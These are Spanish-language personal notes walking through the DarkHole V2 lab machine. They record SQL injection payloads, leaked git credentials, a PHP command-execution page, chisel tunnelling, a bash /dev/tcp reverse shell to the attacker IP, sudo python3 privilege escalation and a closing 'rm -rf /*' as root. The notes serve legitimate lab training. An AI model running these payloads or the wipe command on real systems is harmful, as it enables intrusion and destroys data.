
[[01 Reconocimiento, Escaneo, Enumeración]]



```bash

Lanza Burpsuite (Tengo FoxyProxy en navegador)

intercept on

Formulario; login: admin@admin.com password:admin
(se la inventa)

Burpsuite: (CTRL + r) pestaña Repeater
SQLI (arriba)
SEND
email=admin%40admin.com&password=admin&button=
(CAMBIA) email=admin%40admin.com'&password=admin&button=
SEND
(CAMBIA) email=admin%40admin.com'+or+1%3d1--+-&password=admin&button=
SEND
(CAMBIA) email=admin%40admin.com'+or+sleep(5)--+-&password=admin&button=
SEND
El autor del vídeo dice que por aquí no se puede hacer ningún SQL inyection



whatweb http://192.168.240.128
http://192.168.240.128 [200 OK] Apache[2.4.41], Cookies[PHPSESSID], Country[RESERVED][ZZ], HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[192.168.240.128], Title[DarkHole V2]
(dice que no pone nada)


```


```bash


navegador: 192.168.240.128:80/.git/
  (acordarse, que cogión ésto de nmap)

$ cd content/

$ wget -r http://192.168.240.128:80/.git/

(lo baja)
$ cd 192.168.240.128/
$ tree             
.
├── icons
│   ├── back.gif
│   ├── blank.gif
│   ├── folder.gif
│   └── unknown.gif
├── index.html
├── login.php
└── style
    ├── home.jpg
    ├── index.css
    ├── login.css
    └── login.jpg
    
$ ls -la
	total 28
	drwxrwxr-x 5 kali kali 4096 Aug 24 14:06 .
	drwxrwxr-x 3 kali kali 4096 Aug 24 14:06 ..
	drwxrwxr-x 7 kali kali 4096 Aug 24 14:06 .git
	drwxrwxr-x 2 kali kali 4096 Aug 24 14:06 icons
	-rw-rw-r-- 1 kali kali  740 Aug 24 14:06 index.html
	-rw-rw-r-- 1 kali kali 1026 Aug 24 14:06 login.php
	drwxrwxr-x 2 kali kali 4096 Aug 24 14:06 style

$ cat login.php     

	<link rel="stylesheet" href="style/login.css">
	<head>
	    <script src="https://kit.fontawesome.com/fe909495a1.js" crossorigin="anonymous"></script>
	    <link rel="stylesheet" href="Project_1.css">
	    <title>Home</title>
	</head>
	
	<body>
	
	<div class="container">
	    <h1>👋 Welcome</h1>
	    <!-- <a href="file:///C:/Users/SAURABH%20SINGH/Desktop/HTML5/PROJECTS/Project%201/Project_1.html"><h1>Sign In</h1></a> -->
	    <!-- <a href="file:///C:/Users/SAURABH%20SINGH/Desktop/HTML5/PROJECTS/Project%201/P2.html">  <h1>Log In</h1></a> -->
	    <form action="" method="post">
	    <div class="box">
	        <i  class="fas fa-envelope"></i>
	        <input type="email" name="email" id="email"  placeholder="Enter Your Email" required>
	    </div>
	    <div class="box">
	        <i  class="fas fa-key"></i>
	        <input type="password" name="password" id="password" placeholder="Enter Your Password" required>
	    </div>
	        <button id="btn" name="button">Login</button>
	    </form>
	
	
	</div>
	
	</body>                                                                                     

$ git log
	commit 0f1d821f48a9cf662f285457a5ce9af6b9feb2c4 (HEAD -> master)
	Author: Jehad Alqurashi <anmar-v7@hotmail.com>
	Date:   Mon Aug 30 13:14:32 2021 +0300
	
	    i changed login.php file for more secure
	
	commit a4d900a8d85e8938d3601f3cef113ee293028e10
	Author: Jehad Alqurashi <anmar-v7@hotmail.com>
	Date:   Mon Aug 30 13:06:20 2021 +0300
	
	    I added login.php file with default credentials
	
	commit aa2a5f3aa15bb402f2b90a07d86af57436d64917
	Author: Jehad Alqurashi <anmar-v7@hotmail.com>
	Date:   Mon Aug 30 13:02:44 2021 +0300
	
	    First Initialize

$ git log --oneline
	0f1d821 (HEAD -> master) i changed login.php file for more secure
	a4d900a I added login.php file with default credentials
	aa2a5f3 First Initialize

$ git show a4d900a        
	commit a4d900a8d85e8938d3601f3cef113ee293028e10
	Author: Jehad Alqurashi <anmar-v7@hotmail.com>
	Date:   Mon Aug 30 13:06:20 2021 +0300
	
	    I added login.php file with default credentials
	
	diff --git a/login.php b/login.php
	index e69de29..8a0ff67 100644
	--- a/login.php
	+++ b/login.php
	@@ -0,0 +1,42 @@
	+<?php
	+session_start();
	+require 'config/config.php';
	+if($_SERVER['REQUEST_METHOD'] == 'POST'){
	+    if($_POST['email'] == "lush@admin.com" && $_POST['password'] == "321"){
	+        $_SESSION['userid'] = 1;
	+        header("location:dashboard.php");
	+        die();
	+    }
	+
	+}
	+?>
	+
	+<link rel="stylesheet" href="style/login.css">
	+<head>
	+    <script src="https://kit.fontawesome.com/fe909495a1.js" crossorigin="anonymous"></script>
	+    <link rel="stylesheet" href="Project_1.css">
	+    <title>Home</title>
	+</head>
	+
	+<body>
	+
	+<div class="container">
	+    <h1>👋 Welcome</h1>
	+    <!-- <a href="file:///C:/Users/SAURABH%20SINGH/Desktop/HTML5/PROJECTS/Project%201/Project_1.html"><h1>Sign In</h1></a> -->
	+    <!-- <a href="file:///C:/Users/SAURABH%20SINGH/Desktop/HTML5/PROJECTS/Project%201/P2.html">  <h1>Log In</h1></a> -->
	+    <form action="" method="post">
	+    <div class="box">
	+        <i  class="fas fa-envelope"></i>
	+        <input type="email" name="email" id="email"  placeholder="Enter Your Email" required>
	+    </div>
	+    <div class="box">
	+        <i  class="fas fa-key"></i>
	+        <input type="password" name="password" id="password" placeholder="Enter Your Password" required>
	+    </div>
	+        <button id="btn" name="button">Login</button>
	+    </form>
	:




```


```bash

Navegador: http://192.168.240.128/login.php

user: lush@admin.com
password: 321
(nos va a un nuevo formulario)

Nota- En Burpsuite, si queremos codear un url, tenemos que seleccionar la parte deseada, y luego CTRL + u

(BurpSuite)
Navegador: http://192.168.240.128/dashboard.php?id=1
Crl + R (Repeater)
SQLI
GET /dashboard.php?id=1'+order+by+6--+- HTTP/1.1
SEND
GET /dashboard.php?id=1'+union+select+1,2,3,4,5,6--+- HTTP/1.1
SEND
GET /dashboard.php?id=2'+union+select+1,2,3,4,5,6--+- HTTP/1.1
SEND
GET /dashboard.php?id=2'+union+select+1,2,"test",4,5,6--+- HTTP/1.1
SEND
GET /dashboard.php?id=2'+union+select+1,2,database(),4,5,6--+- HTTP/1.1
SEND
     (en el campo Email = darkhole_2)
GET /dashboard.php?id=2'+union+select+1,2,schema_name,4,5,6+from+information_schema.schemata--+- HTTP/1.1
     (en el campo Email = mysql)
     Nota- no lo muestra todo... Intentamos ver el código, e idem... Lo 
     hacemos con la siguiente instrucción (mirar)
     
     
(Damos a la pestaña Pretty)
Filtramos por mysql

GET /dashboard.php?id=2'+union+select+1,2,group_concat(schema_name),4,5,6+from+information_schema.schemata
	(en el campo Email = mysql,information_schema,performance_schema,sys,darkhole_2)
	
(Damos a la pestaña Pretty)
Filtramos por mysql (para verlas todas, ya que en el campo no se ven todas)
	
GET /dashboard.php?id=2'+union+select+1,2,load_file("/etc/passwd"),4,5,6+from+information_schema.schemata--+- HTTP/1.1
SEND
   (no sale, dice el autor del vídeo que puede ser mucha 'tralla')

GET /dashboard.php?id=2'+union+select+1,2,group_concat(table_name),4,5,6+from+information_schema.tables+where+table_schema%3d'darkhole_2'--+- HTTP/1.1
SEND
	(en el campo Email= ssh,users,ADMINISTRABLE_ROLE_AUTHORIZATIONS,APPLICABLE_ROLES,CHARACTER_SETS,CHECK_CONSTRAINTS,COLLATIONS,COLLATION_CHARACTER_SET_APPLICABILITY,COLUMNS,COLUMNS_EXTENSIONS,COLUMN_PRIVILEGES,COLUMN_STATISTICS,ENABLED_ROLES,ENGINES,EVENTS,FILES,INNODB_BUFFER_PAGE,INNODB_BUFFER_PAGE_LRU,INNODB_BUFFER_POOL_STATS,INNODB_CACHED_INDEXES,INNODB_CMP,INNODB_CMPMEM,INNODB_CMPMEM_RESET,INNODB_CMP_PER_INDEX,INNODB_CMP_PER_INDEX_RESET,INNODB_CMP_RESET,INNODB_COLUMNS,INNODB_DATAFILES,INNODB_FIELDS,INNODB_FOREIGN,INNODB_FOREIGN_COLS,INNODB_FT_BEING_DELETED,INNODB_FT_CONFIG,INNODB_FT_DEFAULT_STOPWORD,INNODB_FT_DELETED,INNODB_FT_INDEX_CACHE,INNODB_FT_INDEX_TABLE,INNODB_INDEXES,INNODB_METRICS,INNODB_SESSION_TEMP_TABLESPACES,INNODB_TABLES,INNODB_TABLESPACES,INNODB_TABLESPACES_BRIEF,INNODB_TABLESTATS,INNODB_TEMP_TABLE_INFO,INNODB_TRX,INNODB_VIRTUAL,KEYWORDS,KEY_COLUMN_USAGE,OPTIMIZER_TRACE,PARAMETERS,PARTITIONS,PLUGINS,PROCESSLIST,PROFILING,REFERENTIAL_CONSTRAINTS,RESOURCE_GROUPS,ROLE_COLUMN_GRANTS,ROLE_ROUTINE_GRANTS,ROLE_TABLE_GR" )

GET /dashboard.php?id=2'+union+select+1,2,group_concat(column_name),4,5,6+from+information_schema.columns+where+table_schema%3d'darkhole_2'+and+table_name%3d'ssh'--+- HTTP/1.1
SEND
	(en el campo Email= id.user.pass)
	
GET /dashboard.php?id=2'+union+select+1,2,group_concat(user,0x3a,pass),4,5,6+from+darkhole_2.ssh--+- 
SEND
	(en el campo Email= jehad:fool)
	
[el anterior es lo mimos que]
GET /dashboard.php?id=2'+union+select+1,2,group_concat(user,0x3a,pass),4,5,6+from+ssh--+- 
SEND

```


```bash

$ ssh jehad@192.168.240.128
jehad@192.168.240.128 s password: fool
Welcome to Ubuntu 20.04.3 LTS (GNU/Linux 5.4.0-216-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Thu 28 Aug 2025 10:03:43 AM UTC

  System load:  0.02               Processes:              240
  Usage of /:   57.5% of 12.69GB   Users logged in:        0
  Memory usage: 19%                IPv4 address for ens33: 192.168.240.128
  Swap usage:   0%

 * Ubuntu 20.04 LTS Focal Fossa has reached its end of standard support on 31 Ma
 
   For more details see:
   https://ubuntu.com/20-04

249 updates can be applied immediately.
165 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

New release '22.04.5 LTS' available.
Run 'do-release-upgrade' to upgrade to it.


Last login: Thu Aug 28 10:00:55 2025 from 192.168.240.129


$ jehad@darkhole:~$ export TERM=xterm

$ jehad@darkhole:~$ pwd
/home/jehad
$ jehad@darkhole:~$ ls -la
total 36
drwxr-xr-x 5 jehad jehad 4096 Sep  3  2021 .
drwxr-xr-x 5 root  root  4096 Sep  2  2021 ..
-rw------- 1 jehad jehad 3073 Sep  3  2021 .bash_history
-rw-r--r-- 1 jehad jehad  220 Sep  2  2021 .bash_logout
-rw-r--r-- 1 jehad jehad 3771 Sep  2  2021 .bashrc
drwx------ 2 jehad jehad 4096 Sep  2  2021 .cache
drwxrwxr-x 3 jehad jehad 4096 Sep  2  2021 .local
-rw-r--r-- 1 jehad jehad  807 Sep  2  2021 .profile
drwx------ 2 jehad jehad 4096 Sep  3  2021 .ssh

$ jehad@darkhole:~$ cat .bash_history | less

$ jehad@darkhole:~$ netstat -nat
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State      
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN     
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN     
tcp        0      0 127.0.0.1:33060         0.0.0.0:*               LISTEN     
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN     
tcp        0      0 127.0.0.1:9999          0.0.0.0:*               LISTEN     
tcp        0    172 192.168.240.128:22      192.168.240.129:54542   ESTABLISHED
tcp6       0      0 :::22                   :::*                    LISTEN     
tcp6       0      0 :::80                   :::*                    LISTEN     

$ jehad@darkhole:~$ ps -faux | grep 9999
losy        1239  0.0  0.0   2608   608 ?        Ss   08:47   0:00      \_ /bin/sh -c  cd /opt/web && php -S localhost:9999
losy        1241  0.0  0.4 193672 18864 ?        S    08:47   0:00          \_ php -S localhost:9999
jehad       9588  0.0  0.0   6300   736 pts/0    S+   11:42   0:00              \_ grep --color=auto 9999

$ jehad@darkhole:~$ cd /opt/web
$ jehad@darkhole:/opt/web$ ls
index.php

$ jehad@darkhole:/opt/web$ cat index.php
<?php
	echo "Parameter GET['cmd']";
	if(isset($_GET['cmd'])){
	echo system($_GET['cmd']);
}
?>


$ jehad@darkhole:/opt/web$ curl "http://localhost:9999/?cmd=whoami" -X GET; echo
Parameter GET['cmd']losy
losy


$ losyjehad@darkhole:/opt/web$ ls -l /home/
total 12
drwxr-xr-x 5 jehad jehad 4096 Sep  3  2021 jehad
drwxr-xr-x 4 lama  lama  4096 Sep  3  2021 lama
drwxr-xr-x 4 losy  losy  4096 Sep  3  2021 losy


$ jehad@darkhole:/opt/web$ curl "http://localhost:9999/index.php?cmd=whoami" -X GET; echo
Parameter GET['cmd']losy
losy


$ jehad@darkhole:/opt/web$ curl "http://localhost:9999/index.php?cmd=id" -X GET; echo
Parameter GET['cmd']uid=1002(losy) gid=1002(losy) groups=1002(losy)
uid=1002(losy) gid=1002(losy) groups=1002(losy)




```



```bash
navegador: chisel github
Nota- Cuando veas un puerto, que internamente está abierto, pero que externamente no lo ves, acudes a chisel.
(máquina atacante)
Ej: nmap -p9999 --open -T5 -v -n 192.168.240.128
    (no lo detecta)
    Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-25 15:41 EDT
	Initiating ARP Ping Scan at 15:41
	Scanning 192.168.240.128 [1 port]
	Completed ARP Ping Scan at 15:41, 0.05s elapsed (1 total hosts)
	Initiating SYN Stealth Scan at 15:41
	Scanning 192.168.240.128 [1 port]
	Completed SYN Stealth Scan at 15:41, 0.03s elapsed (1 total ports)
	Read data files from: /usr/share/nmap
	Nmap done: 1 IP address (1 host up) scanned in 0.18 seconds
	           Raw packets sent: 2 (72B) | Rcvd: 2 (68B)

    nmap -p9999 -T5 -v -n 192.168.240.128
    Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-25 15:41 EDT
	Initiating ARP Ping Scan at 15:41
	Scanning 192.168.240.128 [1 port]
	Completed ARP Ping Scan at 15:41, 0.05s elapsed (1 total hosts)
	Initiating SYN Stealth Scan at 15:41
	Scanning 192.168.240.128 [1 port]
	Completed SYN Stealth Scan at 15:41, 0.03s elapsed (1 total ports)
	Nmap scan report for 192.168.240.128
	Host is up (0.00045s latency).
	
	PORT     STATE  SERVICE
	9999/tcp closed abyss
	MAC Address: 00:0C:29:5C:1F:0F (VMware)
	
	Read data files from: /usr/share/nmap
	Nmap done: 1 IP address (1 host up) scanned in 0.19 seconds
	           Raw packets sent: 2 (72B) | Rcvd: 2 (68B)

Se baja: chisel_1.7.7_linux_amd64.gz 
```


```bash

(desde terminal atacante)
$ cd content/

$ mv /home/kali/Downloads/chisel_1.7.7_linux_amd64.gz chisel.gz
gunzip chisel.gz

$ ls
$ file chisel
	chisel: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, Go BuildID=7_8YJqkxi62boFphyAPw/1S9upq0nqO2kgbZ3a_Dl/RzpzDIMQlYKZaIYq6DLA/5qj-7SInLNYqAPFQWVUA, stripped

$ chmod +x chisel

$ python -m http.server 80
```

```bash
(desde la terminal víctima)
$ jehad@darkhole:/opt/web$ which wget
/usr/bin/wget

$ cd /tmp/
$ jehad@darkhole:/tmp$ wget http://192.168.240.129/chisel
--2025-08-28 11:15:48--  http://192.168.240.129/chisel
Connecting to 192.168.240.129:80... failed: Connection refused.
jehad@darkhole:/tmp$ wget http://192.168.240.129/chisel
--2025-08-28 11:18:11--  http://192.168.240.129/chisel
Connecting to 192.168.240.129:80... failed: Connection refused.
jehad@darkhole:/tmp$ wget http://192.168.240.129/chisel
--2025-08-28 11:19:44--  http://192.168.240.129/chisel
Connecting to 192.168.240.129:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 8077312 (7.7M) [application/octet-stream]
Saving to: ‘chisel’

chisel                                                   100%[===============================================================================================================================>]   7.70M  --.-KB/s    in 0.03s   

2025-08-28 11:19:44 (232 MB/s) - ‘chisel’ saved [8077312/8077312]

chmod +x chisel


```


```bash
(desde la terminal atacante)
(cerramos el servidor python)
$ ./chisel server --reverse -p 1234
	2025/08/25 16:41:20 server: Reverse tunnelling enabled
	2025/08/25 16:41:20 server: Fingerprint AmgHB0dujKzpsMpYbSmIyZYToUwHqNoLKAurKttd9wI=
	2025/08/25 16:41:20 server: Listening on http://0.0.0.0:1234

```

```bash
(desde la terminal victima)
$ ./chisel client 192.168.240.129:1234 R:9999:127.0.0.1:9999
      (antes de dar, mirar la siguiente ventana)
      2025/08/25 20:50:14 client: Connecting to ws://192.168.240.129:1234
	  2025/08/25 20:50:14 client: Connected (Latency 1.263628ms)
	  (si haces otra vez lsof, mirar ventana)

```


```bash
(en otra ventana)
$ lsof -i:9999
   (no hay nadie ocupando este puerto)
```

```bash
$ lsof -i:9999
   COMMAND    PID USER FD   TYPE DEVICE SIZE/OFF NODE NAME
   chisel  373805 kali 8u  IPv6 727426      0t0  TCP *:9999 (LISTEN)

```


```bash
Navegador: localhost:9999
   Parameter GET['cmd']

Navegador: localhost:9999?cmd=whoami
   Parameter GET['cmd']losy losy
   
Navegador: localhost:9999?cmd=ls -l
   Parameter GET['cmd']total 4 -rw-r--r-- 1 root root 95 Sep 3 2021 index.php -rw-r--r-- 1 root root 95 Sep 3 2021 index.php
   (CTRL+u, para verlo mejor)
   Parameter GET['cmd']total 4
	-rw-r--r-- 1 root root 95 Sep  3  2021 index.php
	-rw-r--r-- 1 root root 95 Sep  3  2021 index.php
```


```bash
NOTA- También en vez de con chisel, lo podríamos haber hecho con ssh
(desde terminal atacante)
ssh jehad@192.168.240.128 -L 9999:127.0.0.1:9999
password: (antes)
password: fool (después)
(terminal víctima)
```

```bash
(antes)
$ lsof -i:9999
(después)
$ lsof -i:9999
COMMAND  PID USER FD   TYPE DEVICE SIZE/OFF NODE NAME
ssh     3435 kali 4u  IPv6  15544      0t0  TCP localhost:9999 (LISTEN)
ssh     3435 kali 5u  IPv4  15545      0t0  TCP localhost:9999 (LISTEN)

```


```bash
navegador locahost:9999
Parameter GET['cmd']
```


```bash
(terminal víctima)
$ jehad@darkhole:~$ export TERM=xterm
$ jehad@darkhole:~$ ls

(maquina atacante)
navegador 
localhost:9999/?cmd=whoami
Parameter GET['cmd']losy losy

(maquina víctima)
$ jehad@darkhole:~$ whoami
	jehad

$ jehad@darkhole:~$ lsb_release -a
No LSB modules are available.
Distributor ID: Ubuntu
Description:    Ubuntu 20.04.3 LTS
Release:        20.04
Codename:       focal


```

```bash
(maquina atacante)
$ nc -nlvp 443
listening on [any] 443 ...


navegador 
localhost:9999/?cmd=bash -c "bash -i>%26 /dev/tcp/192.168.240.129/443 0>%261"

(máquina atacante) (ahora máquina víctima) (nos da prompt el nc)
$ losy@darkhole:/opt/web$ whoami
whoami
losy

(hacemos esto para lanzar una pseudo consola)
$ losy@darkhole:/opt/web$ script /dev/null -c bash
script /dev/null -c bash
Script started, file is /dev/null

$ losy@darkhole:/opt/web$ tty
tty
/dev/pts/1

(si ahora, hicieramos CTRL+C, la shell desaparecería, y eso no nos interesa)
losy@darkhole:/opt/web$ ^Z
zsh: suspended  nc -nlvp 443

$ stty raw -echo; fg
[1]  + continued  nc -nlvp 443
		reset xterm 
		(normalmete, cuando hacemos esto, nos reinicia la configura-
		ción de la terminal y ya estás en una consola operativa, en la que hacer         CTROl+ C sin problema)
		
$ losy@darkhole:/opt/web$ ^C
$ losy@darkhole:/opt/web$ ^C
$ losy@darkhole:/opt/web$ ^C
$ losy@darkhole:/opt/web$ ^C
     (ahora lo que no funciona es CTRL + L)
(lo arreglamos)
$ losy@darkhole:/opt/web$ export TERM=xterm
     
$ losy@darkhole:/opt/web$ whoami
losy

$ losy@darkhole:/opt/web$ cd 
$ losy@darkhole:~$

$ losy@darkhole:~$ ls
user.txt
$ losy@darkhole:~$ cat user.txt
DarkHole{'This_is_the_life_man_better_than_a_cruise'}  🏁
Nota- En Vulhub, las flags son así :-)

$ losy@darkhole:~$ ls -l /home/
total 12
drwxr-xr-x 5 jehad jehad 4096 Sep  3  2021 jehad
drwxr-xr-x 4 lama  lama  4096 Sep  3  2021 lama
drwxr-xr-x 4 losy  losy  4096 Sep  3  2021 losy

$ losy@darkhole:~$ ls -l /home/jehad
total 0

$ losy@darkhole:~$ ls -l /home/lama
total 0

$ losy@darkhole:~$ cd /root/
bash: cd: /root/: Permission denied

$ losy@darkhole:~$ ls
user.txt
$ losy@darkhole:~$ uname -a
Linux darkhole 5.4.0-81-generic #91-Ubuntu SMP Thu Jul 15 19:09:17 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux

$ losy@darkhole:~$ export TERM=xterm

$ losy@darkhole:~$ whoami
losy

$ losy@darkhole:/$ find \-perm -4000 2>/dev/null
./usr/bin/sudo
./usr/bin/passwd
./usr/bin/chfn
./usr/bin/chsh
./usr/bin/fusermount
./usr/bin/gpasswd
./usr/bin/pkexec
./usr/bin/newgrp
./usr/bin/umount
./usr/bin/mount
./usr/bin/su
./usr/bin/at
./usr/lib/openssh/ssh-keysign
./usr/lib/dbus-1.0/dbus-daemon-launch-helper
./usr/lib/policykit-1/polkit-agent-helper-1
./usr/lib/eject/dmcrypt-get-device
./usr/lib/snapd/snap-confine
./snap/core20/2599/usr/bin/chfn
./snap/core20/2599/usr/bin/chsh
./snap/core20/2599/usr/bin/gpasswd
./snap/core20/2599/usr/bin/mount
./snap/core20/2599/usr/bin/newgrp
./snap/core20/2599/usr/bin/passwd
./snap/core20/2599/usr/bin/su
./snap/core20/2599/usr/bin/sudo
./snap/core20/2599/usr/bin/umount
./snap/core20/2599/usr/lib/dbus-1.0/dbus-daemon-launch-helper
./snap/core20/2599/usr/lib/openssh/ssh-keysign
./snap/core18/2934/bin/mount
./snap/core18/2934/bin/ping
./snap/core18/2934/bin/su
./snap/core18/2934/bin/umount
./snap/core18/2934/usr/bin/chfn
./snap/core18/2934/usr/bin/chsh
./snap/core18/2934/usr/bin/gpasswd
./snap/core18/2934/usr/bin/newgrp
./snap/core18/2934/usr/bin/passwd
./snap/core18/2934/usr/bin/sudo
./snap/core18/2934/usr/lib/dbus-1.0/dbus-daemon-launch-helper
./snap/core18/2934/usr/lib/openssh/ssh-keysign
./snap/core18/2940/bin/mount
./snap/core18/2940/bin/ping
./snap/core18/2940/bin/su
./snap/core18/2940/bin/umount
./snap/core18/2940/usr/bin/chfn
./snap/core18/2940/usr/bin/chsh
./snap/core18/2940/usr/bin/gpasswd
./snap/core18/2940/usr/bin/newgrp
./snap/core18/2940/usr/bin/passwd
./snap/core18/2940/usr/bin/sudo
./snap/core18/2940/usr/lib/dbus-1.0/dbus-daemon-launch-helper
./snap/core18/2940/usr/lib/openssh/ssh-keysign

$ losy@darkhole:/$ cd 
$ losy@darkhole:~$ id
uid=1002(losy) gid=1002(losy) groups=1002(losy)

$ losy@darkhole:~$ ls -la
total 36
drwxr-xr-x 4 losy losy 4096 Sep  3  2021 .
drwxr-xr-x 5 root root 4096 Sep  2  2021 ..
-rw------- 1 losy losy 1123 Sep  3  2021 .bash_history
-rw-r--r-- 1 losy losy  220 Sep  2  2021 .bash_logout
-rw-r--r-- 1 losy losy 3771 Sep  2  2021 .bashrc
drwx------ 2 losy losy 4096 Sep  2  2021 .cache
drwxrwxr-x 3 losy losy 4096 Sep  3  2021 .local
-rw-r--r-- 1 losy losy  807 Sep  2  2021 .profile
-rw-rw-r-- 1 losy losy   55 Sep  3  2021 user.txt

$ losy@darkhole:~$ cat .bash_history
...
password: gang
...

$ losy@darkhole:~$ sudo -l
[sudo] password for losy: gang
Matching Defaults entries for losy on darkhole:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User losy may run the following commands on darkhole:
    (root) /usr/bin/python3

$ losy@darkhole:~$ sudo -u root python3
Python 3.8.10 (default, Mar 18 2025, 20:04:55) 
[GCC 9.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import os
>>> os.system("whoami")
root
0
>>> os.system("bash")

$ root@darkhole:/home/losy# 

$ root@darkhole:/home/losy# whoami
root

$ root@darkhole:/home/losy# pwd
/home/losy

$ root@darkhole:/home/losy# cd /root/

$ root@darkhole:~# ls
root.txt  snap

$ root@darkhole:~# cat root.txt
DarkHole{'Legend'} 🏁

$ root@darkhole:~# rm -rf /* 2>/dev/null



```


```bash

Google: reverse shell monkey pentester
(https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
La que estamos usando es: bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
(lo único que cambiamos es el puerto)
Nota: & -> %26 (url encode)
```